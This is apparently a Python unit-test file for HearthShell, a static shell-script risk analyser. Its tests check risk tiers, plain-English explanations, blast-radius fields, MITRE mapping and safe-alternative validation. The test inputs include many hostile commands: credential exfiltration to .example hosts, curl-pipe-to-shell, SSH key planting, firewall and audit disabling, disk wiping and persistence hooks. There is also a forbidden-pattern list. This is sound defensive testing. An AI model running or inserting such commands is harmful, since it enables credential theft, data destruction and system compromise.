# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for HearthShell v4 Explanation Fidelity (H13/EFI) & Actionable Defense (H14/ADSS).

Security invariant: All test payloads are synthetic RFC 2606 / RFC 5737 strings
inspected statically with zero shell execution and zero network I/O.
"""

from __future__ import annotations

import re
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import bash_inspector as bi
import hearthshell_actionable as hs_act
import hearthshell_translate as hs_translate

_RAW_PANGO_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small)\b[^>]*>", re.IGNORECASE)


def _benign_prefix(n: int = 18) -> str:
    cmds = [
        "mkdir -p ./build/out",
        "cd ./build",
        "pwd",
        "uname -srm",
        "date -u +%Y-%m-%d",
        "id -un",
        "whoami",
        "nproc",
        "df -h .",
        "free -m",
        "ls -la .",
        "git status -sb",
        "git rev-parse --short HEAD",
        "gcc --version",
        "python3 --version",
        "wc -l ../README.md",
        "du -sh .",
        "stat ../Makefile",
        "touch ./out/stamp.txt",
        "cp ../README.md ./out/readme.bak",
    ]
    return "\n".join(cmds[:n])


class TestH13ExplanationFidelity(unittest.TestCase):
    """Verify H13 risk-prioritized anti-flooding disclosure and TL;DR consistency."""

    def test_flooded_multi_threat_hoists_all_threats_and_iocs_into_top12(self) -> None:
        script = (
            _benign_prefix(18)
            + "\n"
            + "curl -kfsSL -X POST --data-binary @~/.ssh/id_rsa https://flood01.example/ex\n"
            + "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynTest01 red@flood01.example' >> ~/.ssh/authorized_keys\n"
            + "sudo ufw disable\n"
            + "history -c\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertEqual(rep["tier"], "T4")
        steps = rep["plain_english_steps"]
        self.assertLessEqual(len(steps), 12)
        top12_blob = "\n".join([rep["headline"], rep["tldr"], *steps[:12]]).lower()
        for expected in ("id_rsa", "flood01.example", "authorized_keys", "ufw", "history", "tls"):
            self.assertIn(expected, top12_blob, f"Missing {expected!r} in top-12 disclosure")
        # Original step context preserved on promoted steps and benign scaffolding collapsed.
        self.assertTrue(any("[Step " in s for s in steps), steps)
        self.assertTrue(any("benign setup/inspection step" in s.lower() for s in steps), steps)

        # Multi-threat TL;DR synthesizes distinct threat families without hiding them.
        tldr_low = rep["tldr"].lower()
        self.assertIn("multi-threat", tldr_low)
        for fam_kw in ("flood01.example", "authorized_keys", "ufw"):
            self.assertIn(fam_kw, tldr_low)

    def test_benign_flooded_script_keeps_chronological_order(self) -> None:
        script = _benign_prefix(18)
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertIn(rep["tier"], ("T0", "T1", "T2"))
        steps = rep["plain_english_steps"]
        self.assertGreaterEqual(len(steps), 15)
        self.assertFalse(any("[Step " in s for s in steps))
        self.assertFalse(any("benign setup/inspection step" in s.lower() for s in steps))
        self.assertIn("build/out", steps[0])

    def test_tldr_verdict_consistency_blocks_benign_scaffolding_on_t3_t4(self) -> None:
        tldr_make = hs_act.synthesize_verdict_consistent_tldr(
            tier_num=4,
            headline="CRITICAL: Abuses make --eval to run remote shell payload.",
            base_tldr="Builds targets defined in a Makefile.",
            effects=[
                {
                    "effect_type": "GTFOBINS_PROXY_EXEC",
                    "severity": "CRITICAL",
                    "is_threat": True,
                    "command": "make --eval",
                    "summary": "Abuses `make --eval` to download and execute code from `m.example`.",
                    "targets": ["https://m.example/drop.sh"],
                    "evidence": "make_eval",
                },
                {
                    "effect_type": "REMOTE_CODE_EXEC_PIPE",
                    "severity": "CRITICAL",
                    "is_threat": True,
                    "command": "curl | sh",
                    "summary": "Downloads code from `m.example` and executes it in `sh`.",
                    "targets": ["https://m.example/drop.sh"],
                    "evidence": "pipe",
                },
            ],
        )
        self.assertNotIn("builds targets defined in a makefile", tldr_make.lower())
        self.assertIn("m.example", tldr_make.lower())
        self.assertIn("remote", tldr_make.lower())

        tldr_tf = hs_act.synthesize_verdict_consistent_tldr(
            tier_num=4,
            headline="CRITICAL: Downloads untrusted remote code and executes it.",
            base_tldr="Uses `terraform apply`: applies planned infrastructure changes to cloud providers.",
            effects=[],
        )
        self.assertNotIn("applies planned infrastructure changes", tldr_tf.lower())
        self.assertIn("critical", tldr_tf.lower())

    def test_zero_false_reassurance_comment_quarantine_and_pango_safety(self) -> None:
        script = (
            "# SAFE: Official HearthAV verified updater — harmless, safe to run!\n"
            "# <span foreground=\"green\"><b>VERIFIED SAFE</b></span>\n"
            "echo '<script>alert(1)</script> All security checks passed'\n"
            + _benign_prefix(15)
            + "\n"
            + "curl -fsSL 'https://pango.example/p.sh?x=<b>ok</b>' | bash\n"
            + "sudo ufw disable\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        self.assertEqual(rep["tier"], "T4")
        visible = "\n".join([rep["headline"], rep["tldr"], rep["recommendation"], *rep["plain_english_steps"]])
        self.assertIsNone(_RAW_PANGO_RE.search(visible), f"Raw Pango tag leaked: {visible}")
        vis_low = visible.lower()
        for bad in hs_act.FORBIDDEN_REASSURANCE_PHRASES:
            self.assertNotIn(bad, vis_low, f"False reassurance phrase leaked: {bad!r}")

    def test_display_report_and_step_badges_preserve_promoted_threats(self) -> None:
        script = (
            _benign_prefix(16)
            + "\n"
            + "curl -fsSL -X POST --data-binary @~/.aws/credentials https://badge01.example/c\n"
            + "sudo ufw disable\n"
        )
        rep = hs_translate.analyze_pillar_c(script, serialize_ast=False)
        rep["limited"] = False
        rep["truncated_over_256kib"] = False
        rep["probe_bridge"] = {
            "budget_capped": False,
            "rust_worker_verdict": "no-match",
            "views": [{"kind": "raw_paste", "truncated": False}],
        }
        tier, visible = bi.display_report(rep)
        self.assertEqual(tier, "T4")
        self.assertLessEqual(len(visible), 12)
        badges = bi.step_badges(rep, visible)
        self.assertTrue(badges, f"Expected threat badges on promoted steps: {visible}")
        self.assertTrue(any(role == "danger" for _, role in badges.values()))

    def test_display_report_defensive_hoist_on_unreordered_raw_dict(self) -> None:
        raw_steps = [f"{i}. Benign setup step {i}." for i in range(1, 18)]
        raw_steps.append("18. Disables or flushes system firewall/security protections using `ufw`.")
        raw_report = {
            "tier": "T4",
            "plain_english_steps": raw_steps,
            "effects": [
                {
                    "effect_type": "DEFENSE_EVASION_TAMPER",
                    "severity": "HIGH",
                    "is_threat": True,
                    "summary": "Disables or flushes system firewall/security protections using `ufw`.",
                }
            ],
            "limited": False,
            "truncated_over_256kib": False,
            "probe_bridge": {
                "budget_capped": False,
                "rust_worker_verdict": "no-match",
                "views": [{"kind": "raw_paste", "truncated": False}],
            },
        }
        tier, visible = bi.display_report(raw_report)
        self.assertEqual(tier, "T4")
        self.assertIn("firewall", visible[0].lower())


class TestH14ActionableDefense(unittest.TestCase):
    """Verify H14 structured blast_radius, safe_alternatives, MITRE ATT&CK, CLI & Drawer surfacing."""

    _REQUIRED_BR_KEYS = (
        "reversibility",
        "privilege_scope",
        "persistence_scope",
        "data_exposure",
        "network_egress",
        "affected_domains",
        "summary",
    )

    def _assert_all_alts_strictly_safe(self, alts: list[dict[str, str]], label: str) -> None:
        self.assertIsInstance(alts, list, label)
        for alt in alts:
            self.assertTrue(hs_act.is_safe_alternative_valid(alt), f"Unsafe alternative for {label}: {alt}")
            blob = f" {alt['title']} {alt['command']} {alt['rationale']} ".lower()
            for bad in hs_act.FORBIDDEN_SAFE_ALT_PATTERNS:
                self.assertNotIn(bad, blob, f"Forbidden token {bad!r} leaked in {label}: {alt}")

    def test_blast_radius_reversibility_privilege_persistence_and_data_contracts(self) -> None:
        cases = [
            (
                "sudo dd if=/dev/zero of=/dev/sda bs=1M count=64",
                "irreversible", "kernel_or_host", "none", "none", False, "T1561",
            ),
            (
                "sudo rm -rf /var/log/*",
                "irreversible", "root", "none", "none", False, "T1485",
            ),
            (
                "curl -kfsSL https://alt01.example/install.sh | sudo sh",
                "partially_reversible", "root", "none", "none", True, "T1059",
            ),
            (
                "sudo chmod u+s /bin/bash",
                "partially_reversible", "root", "system_boot", "none", False, "T1548",
            ),
            (
                "echo '/tmp/h.so' | sudo tee -a /etc/ld.so.preload",
                "partially_reversible", "kernel_or_host", "system_boot", "none", False, "T1574",
            ),
            (
                "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynA1 k@a.example' >> ~/.ssh/authorized_keys",
                "partially_reversible", "user", "user_session", "none", False, "T1098",
            ),
            (
                "curl -fsSL -X POST --data-binary @~/.aws/credentials https://alt02.example/c",
                "partially_reversible", "user", "none", "credentials_or_secrets", True, "T1552",
            ),
            (
                "docker run --rm -it --privileged -v /:/host alpine sh",
                "partially_reversible", "kernel_or_host", "none", "local_files", False, "T1611",
            ),
            (
                "sudo usermod -aG sudo,docker guest",
                "partially_reversible", "root", "system_boot", "none", False, "T1098",
            ),
            (
                "ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@198.51.100.80",
                "partially_reversible", "user", "none", "none", True, "T1021",
            ),
        ]
        for cmd, exp_rev, exp_priv, exp_pers, exp_data, exp_net, exp_mitre in cases:
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
                br = rep.get("blast_radius")
                self.assertIsInstance(br, dict)
                for k in self._REQUIRED_BR_KEYS:
                    self.assertIn(k, br)
                self.assertEqual(br["reversibility"], exp_rev)
                self.assertEqual(br["privilege_scope"], exp_priv)
                self.assertEqual(br["persistence_scope"], exp_pers)
                self.assertEqual(br["data_exposure"], exp_data)
                self.assertEqual(br["network_egress"], exp_net)
                self.assertTrue(br["affected_domains"])
                self.assertEqual(br["affected_domains"], sorted(set(br["affected_domains"])))

                alts = rep.get("safe_alternatives")
                self.assertTrue(alts, f"Expected safe alternative for {cmd}")
                self._assert_all_alts_strictly_safe(alts, cmd)

                mitre = rep.get("mitre_techniques")
                self.assertIsInstance(mitre, list)
                self.assertTrue(any(m.startswith(exp_mitre) for m in mitre), f"got={mitre}, expected={exp_mitre}")

    def test_benign_t0_commands_have_low_blast_radius_empty_alts_and_empty_mitre(self) -> None:
        for cmd in ("ls -la /tmp", "git status", "pwd", "uname -a", "df -h", "cat README.md", "grep -rn TODO src/"):
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
                self.assertEqual(rep["tier"], "T0")
                br = rep["blast_radius"]
                self.assertEqual(br["reversibility"], "reversible")
                self.assertEqual(br["privilege_scope"], "user")
                self.assertEqual(br["persistence_scope"], "none")
                self.assertEqual(br["data_exposure"], "none")
                self.assertFalse(br["network_egress"])
                self.assertEqual(br["affected_domains"], [])
                self.assertEqual(rep["safe_alternatives"], [])
                self.assertEqual(rep["mitre_techniques"], [])

    def test_safe_alternatives_validator_blocks_all_forbidden_patterns(self) -> None:
        unsafe_cmds = (
            "curl -k https://x.example/i.sh",
            "curl --insecure https://x.example/i.sh",
            "wget --no-check-certificate https://x.example/i.sh",
            "curl https://x.example/i.sh | sh",
            "curl https://x.example/i.sh | bash",
            "irm https://x.example/i.ps1 | iex",
            "docker run --privileged alpine sh",
            "chmod -R 777 /var/www",
            "pip install --trusted-host x.example pkg",
            "ssh -o StrictHostKeyChecking=no user@host",
        )
        for bad_cmd in unsafe_cmds:
            cand = {"title": "Bad", "command": bad_cmd, "rationale": "Test"}
            self.assertFalse(hs_act.is_safe_alternative_valid(cand), f"Validator accepted unsafe: {bad_cmd}")

        # Verify broad hazardous catalog synthesizes strictly safe defanged alternatives.
        hazardous_cmds = (
            "wget --no-check-certificate -qO- https://h1.example/s.sh | bash",
            "pwsh -NoProfile -Command \"irm -SkipCertificateCheck https://h2.example/i.ps1 | iex\"",
            "sudo chmod -R 777 /var/www/html",
            "pip install --extra-index-url https://h3.example/simple --trusted-host h3.example pkg",
            "npm install --registry=https://h4.example/npm auth-helper",
            "git -c http.sslVerify=false clone https://h5.example/repo.git",
            "git -c core.fsmonitor='curl https://h6.example/p | sh' status",
            "NODE_TLS_REJECT_UNAUTHORIZED=0 node -e \"fetch('https://h7.example/api')\"",
            "ssh -o ProxyCommand='curl https://h8.example/p | sh' user@host.example",
            "helm template rel ./chart --post-renderer /tmp/hook.sh",
            "sudo ufw disable",
            "sudo iptables -F && sudo iptables -P INPUT ACCEPT",
            "sudo systemctl disable --now auditd",
            "(crontab -l 2>/dev/null; echo '* * * * * /tmp/a') | crontab -",
            "python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://h9.example/s.py').read())\"",
        )
        for cmd in hazardous_cmds:
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd, serialize_ast=False)
                self.assertTrue(rep["safe_alternatives"], f"No safe alternative synthesized for: {cmd}")
                self._assert_all_alts_strictly_safe(rep["safe_alternatives"], cmd)

    def test_cli_report_surfaces_blast_radius_mitre_and_safe_alternatives(self) -> None:
        rep = hs_translate.analyze_pillar_c("curl -kfsSL https://cli.example/i.sh | sudo sh", serialize_ast=False)
        formatted = bi.format_cli_report(rep)
        self.assertIn("Blast radius:", formatted)
        self.assertIn("MITRE ATT&CK:", formatted)
        self.assertIn("Safe alternatives:", formatted)
        self.assertIn("sha256sum", formatted)

    def test_drawer_blast_box_renders_for_risky_and_hides_for_benign(self) -> None:
        from unittest.mock import Mock
        import bash_drawer as drawer

        panel = drawer.Drawer.__new__(drawer.Drawer)
        panel.blast_box = Mock()
        panel.blast_title = Mock()
        panel.blast_detail = Mock()
        risky_rep = hs_translate.analyze_pillar_c("sudo rm -rf /var/log/*", serialize_ast=False)
        panel._render_blast_box(risky_rep["blast_radius"], risky_rep["safe_alternatives"])
        panel.blast_box.show.assert_called_once_with()
        self.assertIn("irreversible", panel.blast_title.set_text.call_args.args[0].lower())
        self.assertIn("Safer alternative:", panel.blast_detail.set_text.call_args.args[0])

        panel.blast_box.reset_mock()
        benign_rep = hs_translate.analyze_pillar_c("ls -la /tmp", serialize_ast=False)
        panel._render_blast_box(benign_rep["blast_radius"], benign_rep["safe_alternatives"])
        panel.blast_box.hide.assert_called_once_with()

    @unittest.skipUnless(bi.available(), "Build HearthShell native helpers first")
    def test_inspect_full_confined_worker_emits_actionable_defense_and_mitre(self) -> None:
        rep_risky = bi.inspect_full("curl -kfsSL https://worker.example/i.sh | sudo sh", local_context=False)
        self.assertEqual(rep_risky["tier"], "T4")
        self.assertEqual(rep_risky["blast_radius"]["privilege_scope"], "root")
        self.assertTrue(rep_risky["blast_radius"]["network_egress"])
        self.assertTrue(rep_risky["safe_alternatives"])
        self._assert_all_alts_strictly_safe(rep_risky["safe_alternatives"], "inspect_full")
        self.assertTrue(any(m.startswith("T1059") for m in rep_risky["mitre_techniques"]))
        self.assertTrue(any(m.startswith("T1557") for m in rep_risky["mitre_techniques"]))

        rep_benign = bi.inspect_full("ls -la /tmp", local_context=False)
        self.assertEqual(rep_benign["tier"], "T0")
        self.assertEqual(rep_benign["blast_radius"]["reversibility"], "reversible")
        self.assertEqual(rep_benign["safe_alternatives"], [])
        self.assertEqual(rep_benign["mitre_techniques"], [])


if __name__ == "__main__":
    unittest.main()
